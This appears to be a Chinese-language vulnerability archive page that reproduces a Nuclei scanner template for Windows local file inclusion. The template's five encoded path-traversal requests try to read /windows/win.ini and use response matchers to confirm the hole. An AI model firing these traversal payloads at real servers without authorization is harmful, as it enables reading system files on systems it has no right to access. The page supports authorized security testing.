---
title: 'windows-lfi-fuzzing: Windows - Local File Inclusion Fuzzing'
cve: ''
severity: 高危
type: ''
vendor: microsoft
product: Windows
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/fuzzing/windows-lfi-fuzzing.yaml
biupoc_url: https://poc.biu.life/ti/RYFXRf0quk_hCTWnd-EfMh_rnKuU6kJZVoARq_QrwOcYf9FTSoP-LDxirjXJnfB5hOjc5i6jzJuw3iUwo5RkgO1ldcUfIADvYG48
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/fuzzing/windows-lfi-fuzzing.yaml
- https://github.com/danielmiessler/SecLists/tree/master/Fuzzing/LFI
- https://gist.github.com/korrosivesec/a339e376bae22fcfb7f858426094661e
- https://s4e.io/tools/local-file-inclusion-windows-fuzz-scanner
- https://www.gracefulsecurity.com/path-traversal-cheat-sheet-windows/
- https://security.stackexchange.com/questions/211594/local-file-inclusion-post-exploitation
---

# windows-lfi-fuzzing: Windows - Local File Inclusion Fuzzing

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RYFXRf0quk_hCTWnd-EfMh_rnKuU6kJZVoARq_QrwOcYf9FTSoP-LDxirjXJnfB5hOjc5i6jzJuw3iUwo5RkgO1ldcUfIADvYG48) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Windows
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fuzzing for /windows/win.ini.

## PoC

```yaml
id: windows-lfi-fuzzing

info:
  name: Windows - Local File Inclusion Fuzzing
  author: matejsmycka
  severity: high
  description: |
    Fuzzing for /windows/win.ini.
  tags: fuzz,windows,lfi,fuzzing,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/.%252e/.%252e/.%252e/.%252e/.%252e/.%252e/windows/win.ini"
      - "{{BaseURL}}/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/windows/win.ini"
      - "{{BaseURL}}/..%5c..%5c..%5c..%5c..%5c..%5cwindows/win.ini"
      - "{{BaseURL}}/..%2f..%2f..%2f..%2f..%2f..%2fwindows/win.ini"
      - "{{BaseURL}}/../../../../../../windows/win.ini"

    stop-at-first-match: true

    matchers:
      - type: word
        part: body
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and
# digest: 4a0a0047304502206fa07cb28d821067f0dacfbf8cd0444921513171ea214855b8e24f4c0ccd200a022100dea13643a53b720cee1e71b30bf3f7c0314bd9e97aeb7763c408fe2f11934a19:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_windows-lfi-fuzzing-windows-local-file-inclusion-fuzzing.yaml`](../../pocs/2025/2025_windows-lfi-fuzzing-windows-local-file-inclusion-fuzzing.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/fuzzing/windows-lfi-fuzzing.yaml
- https://github.com/danielmiessler/SecLists/tree/master/Fuzzing/LFI
- https://gist.github.com/korrosivesec/a339e376bae22fcfb7f858426094661e
- https://s4e.io/tools/local-file-inclusion-windows-fuzz-scanner
- https://www.gracefulsecurity.com/path-traversal-cheat-sheet-windows/
- https://security.stackexchange.com/questions/211594/local-file-inclusion-post-exploitation
